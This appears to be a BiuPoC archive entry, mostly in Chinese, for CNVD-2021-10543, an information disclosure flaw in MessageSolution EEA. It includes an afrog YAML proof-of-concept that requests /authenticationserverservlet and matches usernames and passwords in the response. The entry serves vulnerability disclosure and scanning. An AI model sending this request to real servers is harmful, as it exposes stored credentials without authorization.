---
title: 'CNVD-2021-10543: EEA Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: EEA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-10543.yaml
biupoc_url: https://poc.biu.life/ti/dPeP0zBqNQFsYoz8ZUOgfDo4exWd6BDOOeEMf7YSpBgZWcGw7i8FMct47oiM6KOedcf4B3fOxYpVpW_U_ENbUB-xsg
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-10543
- https://s4e.io/tools/eea-information-disclosure-cnvd-2021-10543
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-10543.yaml
- https://github.com/emadshanab/goby_poc5/blob/main/MessageSolution_EEA_information_disclosure.json
- https://cloud.tencent.com/developer/article/1806273
- https://www.shawroot.cc/1887.html
- https://www.cnblogs.com/trevain/p/14651929.html
- https://github.com/Henry4E36/CNVD-2021-10543
- https://zhuanlan.zhihu.com/p/360386199
- https://www.modb.pro/db/75716
---

# CNVD-2021-10543: EEA Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dPeP0zBqNQFsYoz8ZUOgfDo4exWd6BDOOeEMf7YSpBgZWcGw7i8FMct47oiM6KOedcf4B3fOxYpVpW_U_ENbUB-xsg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EEA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EEA 存在信息泄露漏洞，攻击者可通过该漏洞获取系统敏感信息。

## PoC

```yaml
id: CNVD-2021-10543

info:
  name: EEA Information Disclosure
  author: Search?=Null
  severity: high
  description: |-
    EEA 存在信息泄露漏洞，攻击者可通过该漏洞获取系统敏感信息。
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-10543
  tags: cnvd,cnvd2021,eea,disclosure
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /authenticationserverservlet
    expression: response.status == 200 && "<username>(.*?)</username>".bmatches(response.body) && "<password>(.*?)</password>".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-10543-eea-information-disclosure.yaml`](../../pocs/2025/2025_cnvd-2021-10543-eea-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-10543.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-10543
- https://s4e.io/tools/eea-information-disclosure-cnvd-2021-10543
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-10543.yaml
- https://github.com/emadshanab/goby_poc5/blob/main/MessageSolution_EEA_information_disclosure.json
- https://cloud.tencent.com/developer/article/1806273
- https://www.shawroot.cc/1887.html
- https://www.cnblogs.com/trevain/p/14651929.html
- https://github.com/Henry4E36/CNVD-2021-10543
- https://zhuanlan.zhihu.com/p/360386199
- https://www.modb.pro/db/75716
